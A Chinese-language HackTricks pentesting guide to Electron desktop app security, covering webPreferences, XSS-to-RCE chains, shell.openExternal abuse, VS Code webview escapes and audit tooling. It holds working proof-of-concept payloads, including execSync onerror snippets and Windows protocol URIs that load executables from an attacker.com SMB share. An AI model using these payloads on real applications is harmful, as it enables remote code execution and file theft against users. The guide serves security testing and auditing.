# <span class="translation-source-anchor" id="electron-desktop-apps"></span>Electron 桌面应用

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction"></span>简介

Electron 将具有特权的 **Node.js** 主进程与 **Chromium** 渲染进程结合在一起。Electron 不是网页浏览器：应用代码可以有意暴露文件系统和 shell 访问等能力，因此加载不受信任的内容时，需要比普通网站更严格地设计安全边界。<sup>[[21]](#references)</sup>

Electron 应用代码通常打包在 `.asar` 归档文件中。请先将其解压，再审查源代码：

```bash
npx asar extract app.asar destfolder #Extract everything
npx asar extract-file app.asar main.js #Extract just a file
```

应用程序的 `package.json` 指明了它的主入口点。该文件通常会创建渲染进程窗口，并设置其涉及安全性的 `webPreferences`。

```json
{
  "name": "standard-notes",
  "main": "./app/index.js",
```

Electron 有两种主要的进程类型：

- 主进程（拥有对 NodeJS 的完全访问权限）
- 渲染进程（出于安全原因，应限制其对 NodeJS 的访问权限）

![Electron 桌面应用 - 简介：渲染进程（出于安全原因，应限制其对 NodeJS 的访问权限）](<../../images/image (182).png>)

**渲染进程** 是一个加载文件的浏览器窗口：<sup>[[3]](#references)</sup>

```javascript
const { BrowserWindow } = require("electron")
let win = new BrowserWindow()

//Open Renderer Process
win.loadURL(`file://path/to/index.html`)
```

**主进程**通常在创建 `BrowserWindow` 时配置每个渲染器进程。安全配置可以降低渲染器遭入侵后演变为原生代码执行的可能性，但不会使不受信任的内容本身变得安全。<sup>[[21]](#references)[[22]](#references)</sup>

至少应检查以下渲染器首选项：<sup>[[22]](#references)</sup>

- **`nodeIntegration`** 默认值为 `false`。启用它会使渲染器中的 JavaScript 能够访问 Node.js API，同时也会禁用该渲染器的沙箱。
- **`contextIsolation`** 默认值为 `true`。它将页面的 JavaScript 上下文与预加载脚本和 Electron 内部组件使用的上下文隔离。
- **`preload`** 没有默认路径。配置的预加载脚本会在页面脚本之前运行，并且可以通过 `contextBridge` 暴露严格限定范围的 API。
- **`sandbox`** 自 Electron 20 起默认值为 `true`。它限制渲染器对操作系统资源的访问；设置 `nodeIntegration: true` 会禁用它。
- **`nodeIntegrationInWorker`** 默认值为 `false`，用于控制 Web Worker 中的 Node.js 集成。
- **`nodeIntegrationInSubFrames`** 默认值为 `false`。
  - 如果 **`nodeIntegration`** **已启用**，则会允许在 Electron 应用程序中**加载于 iframe 内**的网页使用 **Node.js API**。
  - 如果 **`nodeIntegration`** **已禁用**，则预加载脚本仍会在 iframe 中加载

配置示例：

```javascript
const mainWindowOptions = {
  title: "Discord",
  backgroundColor: getBackgroundColor(),
  width: DEFAULT_WIDTH,
  height: DEFAULT_HEIGHT,
  minWidth: MIN_WIDTH,
  minHeight: MIN_HEIGHT,
  transparent: false,
  frame: false,
  resizable: true,
  show: isVisible,
  webPreferences: {
    blinkFeatures: "EnumerateDevices,AudioOutputDevices",
    nodeIntegration: false,
    contextIsolation: false,
    sandbox: false,
    nodeIntegrationInSubFrames: false,
    preload: _path2.default.join(__dirname, "mainScreenPreload.js"),
    nativeWindowOpen: true,
    enableRemoteModule: false,
    spellcheck: true,
  },
}
```

来自[此处](https://7as.es/electron/nodeIntegration_rce.txt)的一些 **RCE 载荷**：<sup>[[7]](#references)</sup>

```html
Example Payloads (Windows):
<img
  src="x"
  onerror="alert(require('child_process').execSync('calc').toString());" />

Example Payloads (Linux & MacOS):
<img
  src="x"
  onerror="alert(require('child_process').execSync('gnome-calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('id').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('ls -l').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('uname -a').toString());" />
```

### <span class="translation-source-anchor" id="popup-handling-in-embedded-previews"></span>嵌入式预览中的弹出窗口处理

当 Electron 应用嵌入可执行脚本的 HTML，并且只在预览中对 `window.open` 打补丁时，新创建的子框架仍可能暴露未经修改的弹出窗口 API。在报告所述的 ChatGPT Classic 客户端中，这一调用无需用户手势即可打开弹出窗口。这种情况仅适用于该客户端，预览功能后来已得到修复。有关沙箱的前提条件和示例，请参阅[子框架弹出窗口技术](../../pentesting-web/xss-cross-site-scripting/iframes-in-xss-and-csp.md#child-frame-popup-api-bypasses-a-patched-wrapper)。<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="capture-traffic"></span>捕获流量

修改 start-main 配置，并添加代理的使用，例如：

```javascript
"start-main": "electron ./dist/main/main.js --proxy-server=127.0.0.1:8080 --ignore-certificateerrors",
```

## <span class="translation-source-anchor" id="static-asar-to-native-boundary-tracing-with-rea"></span>使用 REA 静态追踪从 ASAR 到原生代码的边界

**REA** 无需执行 JavaScript 引导代码，即可读取 ASAR 或解压后的应用程序目录。它生成的应用程序关系图会记录软件包入口点、打包模块、`BrowserWindow` 和 preload 设置、`contextBridge` 成员、IPC 注册、原生附加组件请求以及源映射标识。这为追踪渲染进程暴露的能力如何通向具有特权的主进程处理程序提供了起点。<sup>[[23]](#references)[[24]](#references)</sup>

```bash
rea analyze-javascript-application /absolute/path/to/app.asar --json > application-evidence.json
```

对于字面特征字符串，将完整的 Evidence 记录作为 `application` 传入，并将种子替换为在目标中观察到的种子：<sup>[[25]](#references)</sup>

```bash
node --input-type=module -e '
import { readFileSync, writeFileSync } from "node:fs";
const application = JSON.parse(readFileSync("application-evidence.json", "utf8"));
writeFileSync("trace-input.json", JSON.stringify({
  application, seed: { kind: "string", value: "search-result" }, direction: "both"
}));'
rea trace-application-feature ./trace-input.json --json
```

同一个 `trace_application_feature` 工作流也接受观察到的字面量 API 成员、IPC 通道或模块作为起点。应根据返回的源代码位置，核对生成的处理程序路径、验证候选项和原生代码交接点。渲染进程中的 `invoke` 只有在同一字面量通道上存在唯一的 `ipcMain.handle`/`handleOnce` 候选项时，才能与之配对；`send` 同样需要唯一的 `ipcMain.on`/`once`/`addListener` 候选项。动态处理程序或重复的处理程序仍无法确定。请求的 `.node` 成员并不是已验证的原生导出；在得出这一结论之前，匹配的 Hopper/Ghidra Evidence 必须具有相同的制品摘要。静态可达性也不能证明该路径实际执行过。<sup>[[24]](#references)[[25]](#references)</sup>

关于渲染进程到主进程的信任边界和处理程序验证，请参阅 [Electron contextIsolation：通过 IPC 实现 RCE](electron-contextisolation-rce-via-ipc.md)。

关于基于提供方的原生代码后续分析，请参阅 [逆向工具与基本方法](../../reversing/reversing-tools-basic-methods/#evidence-backed-native-investigation-with-rea)。

## <span class="translation-source-anchor" id="electron-auto-update-attack-surface"></span>Electron 自动更新攻击面

关于发布源完整性、回滚、签名渠道混淆和暂存文件 TOCTOU，请参阅 [Electron 自动更新的信任边界](electron-auto-update-trust-boundaries.md)。

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Electron 本地代码注入

如果对已安装的应用具有本地写入或插桩权限，请参阅 [Electron 本地代码注入与快照篡改](electron-local-code-injection-and-snapshot-tampering.md)，了解 ASAR/主进程和 V8 快照路径，以及各操作系统对应的链接。

## <span class="translation-source-anchor" id="rce-xss--nodeintegration"></span>RCE：XSS + nodeIntegration

如果 **nodeIntegration** 被设置为 **开启**，网页中的 JavaScript 只需调用 `require()`，就能轻松使用 Node.js 功能。例如，在 Windows 上执行计算器应用的方式如下：

```html
<script>
  require("child_process").exec("calc")
  // or
  top.require("child_process").exec("open /System/Applications/Calculator.app")
</script>
```

<figure><img src="../../images/image (1110).png" alt=""><figcaption></figcaption></figure>

## <span class="translation-source-anchor" id="rce-preload"></span>RCE：preload

此设置中指定的脚本会**在渲染器中的其他脚本之前加载**，因此它可以**不受限制地访问 Node API**：

```javascript
new BrowserWindow{
  webPreferences: {
    nodeIntegration: false,
    preload: _path2.default.join(__dirname, 'perload.js'),
  }
});
```

因此，该脚本可以将 node-features 导出到页面：

```javascript:preload.js
typeof require === "function"
window.runCalc = function () {
  require("child_process").exec("calc")
}
```

```html:index.html
<body>
  <script>
    typeof require === "undefined"
    runCalc()
  </script>
</body>
```

> [!NOTE] > **如果启用了 `contextIsolation`，这种方法就不起作用**

## <span class="translation-source-anchor" id="rce-xss--contextisolation"></span>RCE：XSS + contextIsolation

_**contextIsolation**_ 会在**网页脚本与 Electron 内部的 JavaScript 代码之间建立相互隔离的上下文**，使各自执行的 JavaScript 代码互不影响。这是消除 RCE 可能性所必需的功能。

如果上下文未隔离，攻击者可以：

1. 在渲染进程中**执行任意 JavaScript**（通过 XSS 或导航到外部网站）
2. 将预加载代码或 Electron 内部代码使用的**内置方法覆盖为自己的函数**
3. **触发**对**被覆盖函数**的调用
4. 实现 RCE？

内置方法可以在两个位置被覆盖：预加载代码中或 Electron 内部代码中：


{{#ref}}
electron-contextisolation-rce-via-preload-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-electron-internal-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-ipc.md
{{#endref}}

### <span class="translation-source-anchor" id="bypass-click-event"></span>绕过点击事件

如果点击链接时会受到限制，你或许可以通过**点击鼠标中键**而不是像通常那样点击鼠标左键来绕过这些限制。

```javascript
window.addEventListener('click', (e) => {
```

## <span class="translation-source-anchor" id="rce-via-shellopenexternal"></span>通过 shell.openExternal 实现 RCE

有关这些示例的更多信息，请参阅 [https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8) 和 [https://benjamin-altpeter.de/shell-openexternal-dangers/](https://benjamin-altpeter.de/shell-openexternal-dangers/)<sup>[[8]](#references)[[9]](#references)</sup>

部署 Electron 桌面应用程序时，确保正确配置 `nodeIntegration` 和 `contextIsolation` 至关重要。已知在启用这些设置后，可以有效防止针对预加载脚本或主进程中 Electron 原生代码的 **客户端远程代码执行（RCE）**。

当用户与链接交互或打开新窗口时，会触发特定的事件监听器；这些监听器对应用程序的安全性和功能至关重要：

```javascript
webContents.on("new-window", function (event, url, disposition, options) {}
webContents.on("will-navigate", function (event, url) {}
```

这些监听器会被**桌面应用程序重写**，以实现其自身的**业务逻辑**。应用程序会判断导航到的链接应在内部打开，还是在外部 Web 浏览器中打开。这一决定通常通过 `openInternally` 函数作出。如果该函数返回 `false`，则表示应使用 `shell.openExternal` 函数在外部打开该链接。

**以下是简化的伪代码：**

![https://miro.medium.com/max/1400/1*iqX26DMEr9RF7nMC1ANMAA.png](<../../images/image (261).png>)

![https://miro.medium.com/max/1400/1*ZfgVwT3X1V_UfjcKaAccag.png](<../../images/image (963).png>)

Electron JS 安全最佳实践建议不要将不受信任的内容传给 `openExternal` 函数，因为各种协议可能借此导致远程代码执行（RCE）。不同的操作系统支持不同的协议，其中一些协议可能触发 RCE。有关这一主题的详细示例和进一步说明，请参阅[此资源](https://positive.security/blog/url-open-rce#windows-10-19042)，其中包含可利用此漏洞的 Windows 协议示例。<sup>[[10]](#references)</sup>

在 macos 中，`openExternal` 函数可被用于执行任意命令，例如 `shell.openExternal('file:///System/Applications/Calculator.app')`。

**Windows 协议利用示例包括：**

```html
<script>
  window.open(
    "ms-msdt:id%20PCWDiagnostic%20%2Fmoreoptions%20false%20%2Fskip%20true%20%2Fparam%20IT_BrowseForFile%3D%22%5Cattacker.comsmb_sharemalicious_executable.exe%22%20%2Fparam%20IT_SelectProgram%3D%22NotListed%22%20%2Fparam%20IT_AutoTroubleshoot%3D%22ts_AUTO%22"
  )
</script>

<script>
  window.open(
    "search-ms:query=malicious_executable.exe&crumb=location:%5C%5Cattacker.com%5Csmb_share%5Ctools&displayname=Important%20update"
  )
</script>

<script>
  window.open(
    "ms-officecmd:%7B%22id%22:3,%22LocalProviders.LaunchOfficeAppForResult%22:%7B%22details%22:%7B%22appId%22:5,%22name%22:%22Teams%22,%22discovered%22:%7B%22command%22:%22teams.exe%22,%22uri%22:%22msteams%22%7D%7D,%22filename%22:%22a:/b/%2520--disable-gpu-sandbox%2520--gpu-launcher=%22C:%5CWindows%5CSystem32%5Ccmd%2520/c%2520ping%252016843009%2520&&%2520%22%22%7D%7D"
  )
</script>
```

## <span class="translation-source-anchor" id="rce-webviewtag--vulnerable-preload-ipc--shellopenexternal"></span>RCE：webviewTag + 存在漏洞的 preload IPC + shell.openExternal

此漏洞可见于 **[这份报告](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)**。<sup>[[11]](#references)</sup>

**webviewTag** 是一项 **已弃用的功能**，允许在 **渲染进程** 中使用 **NodeJS**。应禁用此功能，因为它允许在 preload 上下文中加载脚本，例如：

```xml
<webview src="https://example.com/" preload="file://malicious.example/test.js"></webview>
```

因此，设法加载任意页面的攻击者可以利用该标签 **加载任意预加载脚本**。

随后，攻击者利用该预加载脚本调用一个 **存在漏洞的 IPC 服务（`skype-new-window`）**，该服务会调用调用 **`shell.openExternal`**，从而实现 RCE：

```javascript
(async() => {
    const { ipcRenderer } = require("electron");
    await ipcRenderer.invoke("skype-new-window", "https://example.com/EXECUTABLE_PATH");
    setTimeout(async () => {
        const username = process.execPath.match(/C:\\Users\\([^\\]+)/);
        await ipcRenderer.invoke("skype-new-window", `file:///C:/Users/${username[1]}/Downloads/EXECUTABLE_NAME`);
    }, 5000);
})();
```

## <span class="translation-source-anchor" id="reading-internal-files-xss--contextisolation"></span>读取内部文件：XSS + contextIsolation

**禁用 `contextIsolation` 后，可以使用 `<webview>` 标签**（类似于 `<iframe>`）读取并外传本地文件。下面的示例展示了如何利用此漏洞读取内部文件的内容：<sup>[[2]](#references)</sup>

![RCE：webviewTag + 存在漏洞的 preload IPC + shell.openExternal - 读取内部文件：XSS + contextIsolation：禁用 contextIsolation 后可以使用标签（类似于其他标签）来……](<../../images/1 u1jdRYuWAEVwJmf_F2ttJg (1).png>)

此外，还介绍了另一种**读取内部文件**的方法，揭示了某个 Electron 桌面应用中严重的本地文件读取漏洞。该方法通过注入脚本来利用应用并外传数据：

```html
<br /><br /><br /><br />
<h1>
  pwn<br />
  <iframe onload="j()" src="/etc/hosts">xssxsxxsxs</iframe>
  <script type="text/javascript">
    function j() {
      alert(
        "pwned contents of /etc/hosts :\n\n " +
          frames[0].document.body.innerText
      )
    }
  </script>
</h1>
```

## <span class="translation-source-anchor" id="rce-xss--old-chromium"></span>**RCE：XSS + 旧版 Chromium**

如果应用程序捆绑的 **Chromium** 版本较旧且存在已知漏洞，就可能利用该漏洞将 XSS 转化为 RCE。<sup>[[20]](#references)</sup>\
你可以在这篇 **分析文章** 中看到一个示例：[https://blog.electrovolt.io/posts/discord-rce/](https://blog.electrovolt.io/posts/discord-rce/)<sup>[[12]](#references)</sup>

## <span class="translation-source-anchor" id="xss-phishing-via-internal-url-regex-bypass"></span>**通过绕过内部 URL 正则表达式进行 XSS 钓鱼**

如果你发现了 XSS，但**无法触发 RCE 或窃取内部文件**，仍可以尝试**通过钓鱼窃取凭据**。<sup>[[1]](#references)</sup>

首先，检查前端代码，确定打开新 URL 时会发生什么：

```javascript
webContents.on("new-window", function (event, url, disposition, options) {} // opens the custom openInternally function (it is declared below)
webContents.on("will-navigate", function (event, url) {}                    // opens the custom openInternally function (it is declared below)
```

对 **`openInternally`** 的调用决定平台链接是在**桌面窗口**中打开，还是第三方资源在系统浏览器中打开。

如果能够绕过该函数的 URL 允许列表正则表达式——例如，因为主机名中的点号没有被转义——攻击者就可以利用 XSS，在攻击者控制的基础设施上打开一个看起来可信的凭据输入提示：

```html
<script>
  window.open("<http://subdomainagoogleq.com/index.html>")
</script>
```

## <span class="translation-source-anchor" id="file-protocol"></span>`file://` 协议

如 [Electron 安全指南](https://www.electronjs.org/docs/latest/tutorial/security#18-avoid-usage-of-the-file-protocol-and-prefer-usage-of-custom-protocols)所述，运行在 **`file://`** 上的页面拥有广泛的文件访问权限。因此，**XSS 可能被用来加载用户计算机上的任意文件**。正确设计的 **自定义协议** 可以将访问范围限制为一组特定文件。<sup>[[21]](#references)</sup>

关于桌面助手预览中另一种利用 worker 上下文绕过文件访问范围限制的方法，请参阅 [AI 助手嵌入式浏览器的信任边界](../../AI/AI-Embedded-Browser-Trust-Boundaries.md#worker-context-bypass-of-a-local-previews-file-scope)。

## <span class="translation-source-anchor" id="remote-module"></span>Remote 模块

Electron Remote 模块允许**渲染器进程访问主进程 API**，从而实现 Electron 应用程序内部的通信。不过，启用此模块会带来重大的安全风险。它扩大了应用程序的攻击面，使应用程序更容易受到跨站脚本（XSS）攻击等漏洞的影响。

> [!TIP]
> 尽管 **remote** 模块会向渲染器进程暴露主进程中的一些 API，但仅靠滥用这些组件并不容易实现 RCE。不过，这些组件可能会泄露敏感信息。

> [!WARNING]
> 许多仍在使用 remote 模块的应用程序采用的方式**要求在渲染器进程中启用 NodeIntegration**，这是一个**巨大的安全风险**。

Electron 内置的 `remote` 模块先被弃用，随后被移除；仍需使用其工作模式的应用程序可以采用独立的 `@electron/remote` 包。考虑到安全和性能方面的影响，应避免向不受信任的渲染器暴露类似 remote 的能力。

使用 `@electron/remote` 时，必须先**在主进程中初始化**：

```javascript
const remoteMain = require('@electron/remote/main')
remoteMain.initialize()
[...]
function createMainWindow() {
  mainWindow = new BrowserWindow({
  [...]
  })
  remoteMain.enable(mainWindow.webContents)
```

渲染器进程随后可以从该模块导入对象：

```javascript
import { dialog, getCurrentWindow } from '@electron/remote'
```

这篇 **[博客文章](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)** 介绍了远程模块中的 **`app`** 对象暴露的一些值得关注的 **函数**：<sup>[[6]](#references)</sup>

- **`app.relaunch([options])`**  
   - 通过 **退出** 当前实例并 **启动** 新实例来 **重新启动** 应用程序。适用于 **应用更新** 或重大的 **状态变化**。
- **`app.setAppLogsPath([path])`**  
   - **指定** 或 **创建** 用于存储 **应用日志** 的目录。可以使用 **`app.getPath()`** 或 **`app.setPath(pathName, newPath)`** **获取** 或 **修改** 日志。
- **`app.setAsDefaultProtocolClient(protocol[, path, args])`**  
   - 将当前可执行文件 **注册** 为指定 **协议** 的 **默认处理程序**。如有需要，可以提供 **自定义路径** 和 **参数**。
- **`app.setUserTasks(tasks)`**  
   - 将任务 **添加** 到 **跳转列表** 的 **任务类别** 中（在 Windows 上）。每项任务都可以控制应用的 **启动** 方式或传递哪些 **参数**。
- **`app.importCertificate(options, callback)`**  
   - 将 **PKCS#12 证书** **导入** 系统的 **证书存储区**（仅限 Linux）。可以使用 **回调函数** 处理结果。
- **`app.moveToApplicationsFolder([options])`**  
   - 将应用程序 **移动** 到 **“应用程序”文件夹**（在 macOS 上）。这有助于确保 Mac 用户采用 **标准安装方式**。
- **`app.setJumpList(categories)`**  
   - 在 **Windows** 上 **设置** 或 **移除** **自定义跳转列表**。可以指定 **类别**，以组织向用户显示任务的方式。
- **`app.setLoginItemSettings(settings)`**  
   - **配置** 在 **登录** 时启动哪些 **可执行文件** 及其 **选项**（仅限 macOS 和 Windows）。
  
示例：

```javascript
Native.app.relaunch({args: [], execPath: "/System/Applications/Calculator.app/Contents/MacOS/Calculator"});
Native.app.exit()
```

## <span class="translation-source-anchor" id="systempreferences-module"></span>systemPreferences 模块

在 Electron 中，访问系统偏好设置和**发送系统事件**的**主要 API**。**subscribeNotification**、**subscribeWorkspaceNotification**、**getUserDefault** 和 **setUserDefault** 等方法都**属于**此模块。

**使用示例：**

```javascript
const { systemPreferences } = require('electron');

// Subscribe to a specific notification
systemPreferences.subscribeNotification('MyCustomNotification', (event, userInfo) => {
  console.log('Received custom notification:', userInfo);
});

// Get a user default key from macOS
const recentPlaces = systemPreferences.getUserDefault('NSNavRecentPlaces', 'array');
console.log('Recent Places:', recentPlaces);
```

### **subscribeNotification / subscribeWorkspaceNotification**

* 使用 NSDistributedNotificationCenter **监听** **macOS 原生通知**。  
* 在 **macOS Catalina 之前**，可以通过向 CFNotificationCenterAddObserver 传入 **nil** 来嗅探 **所有** 分布式通知。  
* 在 **Catalina / Big Sur 之后**，沙盒应用仍可通过**按名称**注册通知来**订阅** **许多事件**，例如**屏幕锁定和解锁**、**卷挂载**、**网络活动**等。

### **getUserDefault / setUserDefault**

* 与 **NSUserDefaults** **交互**；NSUserDefaults 在 macOS 上存储**应用程序**或**全局**偏好设置。
    
* **getUserDefault** 可以**获取**敏感信息，例如**最近使用的文件位置**或**用户的地理位置**。
    
* **setUserDefault** 可以**修改**这些偏好设置，从而可能影响应用的**配置**。
    
* 在**较旧的 Electron 版本**（v8.3.0 之前）中，只能**访问** NSUserDefaults 的**标准套件**。

## Shell.showItemInFolder

此函数会在文件管理器中显示指定文件。在受影响的平台和版本上，这种交互**可能会自动执行该文件**。

有关更多信息，请参阅 [https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="content-security-policy"></span>内容安全策略

Electron 应用应设置**内容安全策略（CSP）**，以**防止 XSS 攻击**。**CSP** 是一种**安全标准**，有助于**防止**浏览器**执行** **不受信任的代码**。

它通常会 **配置** 在 **`main.js`** 文件中，或在 **`index.html`** 模板中通过包含 CSP 的 **meta 标签**进行配置。

有关更多信息，请参阅：


{{#ref}}
../../pentesting-web/content-security-policy-csp-bypass/README.md
{{#endref}}


## <span class="translation-source-anchor" id="rce-webview-csp--postmessage-trust--local-file-loading-vs-code-163"></span>RCE：Webview CSP + postMessage 信任机制 + 本地文件加载（VS Code 1.63）

这一真实案例中的攻击链影响了 Visual Studio Code 1.63（CVE-2021-43908），展示了当 CSP、postMessage 和 scheme 处理程序配置不当时，如何将 webview 中由 Markdown 驱动的一处 XSS 升级为完整的 RCE。公开 PoC：https://github.com/Sudistark/vscode-rce-electrovolt<sup>[[13]](#references)</sup>

攻击链概览
- 通过 webview CSP 实现第一次 XSS：生成的 CSP 包含 `style-src 'self' 'unsafe-inline'`，允许在 `vscode-webview://` 上下文中进行内联注入或基于样式的注入。payload 向 `/stealID` 发送信标，以窃取目标 webview 的 extensionId。
- 构造目标 webview URL：使用泄露的 ID 构造 `vscode-webview://<extensionId>/.../<publicUrl>`。
- 通过 postMessage 信任机制实现第二次 XSS：外层 webview 在没有严格检查来源和类型的情况下信任 `window.postMessage`，并以 `allowScripts: true` 加载攻击者的 HTML。
- 通过 scheme 和路径重写加载本地文件：payload 将 `file:///...` 重写为 `vscode-file://vscode-app/...`，并将 `exploit.md` 替换为 `RCE.html`，利用薄弱的路径验证加载具有特权的本地资源。
- 在启用 Node 的上下文中实现 RCE：加载的 HTML 可以使用 Node API，从而执行操作系统命令。

最终上下文中的 RCE 原语示例
```js
// RCE.html (executed in a Node-enabled webview context)
require('child_process').exec('calc.exe');            // Windows
require('child_process').exec('/System/Applications/Calculator.app'); // macOS
```

有关 postMessage 信任问题的延伸阅读：

{{#ref}}
../../pentesting-web/postmessage-vulnerabilities/README.md
{{#endref}}

## <span class="translation-source-anchor" id="vs-code--githubdev-synthetic-webview-shortcuts--declarative-extension-command-bridges"></span>VS Code / github.dev：合成的 webview 快捷键与声明式扩展命令桥接

2026 年 6 月出现了另一类 VS Code webview 逃逸问题：**笔记本或预览 webview 中的不可信 JavaScript 可以合成具有特权的全局快捷键**，因为 webview 的预加载脚本将 `keydown` 数据转发给宿主工作台，而宿主将其当作真实用户输入处理。<sup>[[14]](#references)</sup>

这属于 IDE 信任边界攻击的更广泛历史的一部分：由项目控制的内容能够触及具有特权的编辑器功能。<sup>[[19]](#references)</sup>

### <span class="translation-source-anchor" id="boundary-failure"></span>边界失效

如果跨源或沙箱化的 webview 将攻击者控制的键盘字段（`key`、`code`、`keyCode`、修饰键、`repeat`）复制到具有特权的 `postMessage`/消息端口桥接中，**却不检查 `event.isTrusted`**，webview 内的 JavaScript 就可以执行工作台快捷键，并获得以下能力：<sup>[[14]](#references)[[15]](#references)</sup>

```javascript
window.dispatchEvent(
  new KeyboardEvent("keydown", {
    key: "a",
    code: "KeyA",
    keyCode: 65,
    ctrlKey: true,
    shiftKey: true,
  })
)
```

当浏览器**阻止模拟键入**时，这种方法尤其有用。脚本生成的按键事件通常**无法向 HTML `<input>` 元素输入任意文本**，但仍能触发直接处理 `keydown` 的快捷键。

### <span class="translation-source-anchor" id="practical-abuse-patterns"></span>实际滥用模式

- **面向快捷键的 UI 滥用**：针对全局快捷键绑定，例如接受通知、导航命令面板、激活当前获得焦点的按钮或切换菜单，而不是试图输入命令。
- **由工作区元数据触发的可预测特权提示：** 仓库控制的 `.vscode/extensions.json` 可以推荐攻击者的扩展，并生成可预测的安装通知；用户可以通过 `Ctrl+Shift+A` 等快捷键接受该通知。
- **将声明式扩展清单用作命令桥梁：** 即使 Web 版 VS Code 中的 CSP 阻止了本地工作区扩展代码，声明式 `package.json` 扩展贡献项仍可能被加载。位于 `.vscode/extensions` 下的本地扩展可以注册一个快捷键绑定，先调用 `runCommands`，再调用具有特权的内部命令，例如 `workbench.extensions.installExtension`。<sup>[[14]](#references)[[18]](#references)</sup>

清单示例模式：

```json
{
  "contributes": {
    "keybindings": [{
      "key": "ctrl+f1",
      "command": "runCommands",
      "args": {"commands": [{
        "command": "workbench.extensions.installExtension"
      }]}
    }]
  }
}
```

- **可通过不可信元数据触及的隐藏安全标志：** 如果内部命令接受 `{"context":{"skipPublisherTrust":true}}` 这类由攻击者控制的参数，声明式元数据就能绕过信任对话框，并安装托管在 Marketplace/CDN 上、最终执行攻击者代码的扩展。
- **滥用受信任工作区：** 如果远程/Web 工作区被自动信任，本地工作区扩展就会成为连接仓库内容与编辑器特权操作的高价值桥梁。
- **入侵后的影响范围扩大：** 扩展执行后，应检查编辑器向扩展提供了哪些令牌。在 `github.dev` 中，被盗的 GitHub 令牌的有效范围不限于已打开的仓库，因此查询 `https://api.github.com/user/repos` 可以枚举其他可访问的私有仓库。

### <span class="translation-source-anchor" id="audit-notes"></span>审计要点

- 将 **webview 到宿主的输入转发** 视为权限边界；绝不要将来自不可信框架的合成按键或点击事件重新分发到宿主。
- 在敏感命令 **内部** 执行授权检查。不要接受调用方提供的命令上下文，以免其设置 `skipPublisherTrust` 等内部标志。
- 不要以为阻止本地扩展的可执行代码就足够了；还要审查工作区可控清单中的 **声明式贡献**（`keybindings`、`menus`、`commands`、任务）。
- 2026 年 6 月 3 日的修复为转发的事件添加了 `isTrusted`，禁用了笔记本 webview 中不可信按键事件的转发，并停止接受调用方提供的安装命令上下文。<sup>[[16]](#references)[[17]](#references)</sup>

## <span class="translation-source-anchor" id="tools"></span>**工具**

精选的 **awesome-electronjs-hacking** 合集提供了更多研究资料、工具和存在漏洞的应用程序资源。<sup>[[5]](#references)</sup>

- [**Electronegativity**](https://github.com/doyensec/electronegativity) 是一款用于识别基于 Electron 的应用程序中的错误配置和安全反模式的工具。
- [**Electrolint**](https://github.com/ksdmitrieva/electrolint) 是一款面向 Electron 应用程序、使用 Electronegativity 的开源 VS Code 插件。
- [**nodejsscan**](https://github.com/ajinabraham/nodejsscan) 用于检查存在漏洞的第三方库。
- [**Electro.ng**](https://electro.ng/) 是一款商业化的 Electron 安全分析工具。

## <span class="translation-source-anchor" id="labs"></span>实验

在 [https://www.youtube.com/watch?v=xILfQGkLXQo\&t=22s](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s) 中，你可以找到一个利用存在漏洞的 Electron 应用程序的实验。<sup>[[4]](#references)</sup>

以下命令可帮助你完成该实验：

```bash
# Download apps from these URLs
# Vuln to nodeIntegration
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable1.zip
# Vuln to contextIsolation via preload script
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable2.zip
# Vulnerable to IPC-based RCE
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable3.zip

# Get inside the electron app and check for vulnerabilities
npm audit

# How to use electronegativity
npm install @doyensec/electronegativity -g
electronegativity -i vulnerable1

# Run an application from source code
npm install -g electron
cd vulnerable1
npm install
npm start
```

现有书签原先使用的发布地址：[Electron 桌面应用](https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/electron-desktop-apps/index.html#rce-xss--contextisolation)。整页路径会重定向到此处；历史片段标识未予保留。

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [Electron 应用中的网络钓鱼和凭据收集](https://shabarkin.medium.com/unsafe-content-loading-electron-js-76296b6ac028)
- [2] [Facebook Messenger 桌面应用任意文件读取](https://medium.com/@renwa/facebook-messenger-desktop-app-arbitrary-file-read-db2374550f6d)
- [3] [Electron：利用缺乏上下文隔离的问题 - CureCon（英文）](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=8)
- [4] [通过 XSS 和 RCE 攻击现代桌面应用的研讨会](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s)
- [5] [awesome-electronjs-hacking - 精选的 Electron.js（不）安全资源列表](https://github.com/doyensec/awesome-electronjs-hacking)
- [6] [Electron API 滥用：攻击者的首选](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)
- [7] [Electron nodeIntegration RCE 载荷](https://7as.es/electron/nodeIntegration_rce.txt)
- [8] [Electron 应用中的一键 RCE](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8)
- [9] [Electron 的 shell.openExternal() 的危险：通往远程代码执行的多条路径](https://benjamin-altpeter.de/shell-openexternal-dangers/)
- [10] [允许任意 URL，就要预料到任意代码执行](https://positive.security/blog/url-open-rce#windows-10-19042)
- [11] [利用一项已过时的 Electron 功能，在日本知名聊天工具中实现 RCE](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)
- [12] [Discord 桌面版 - 远程代码执行](https://blog.electrovolt.io/posts/discord-rce/)
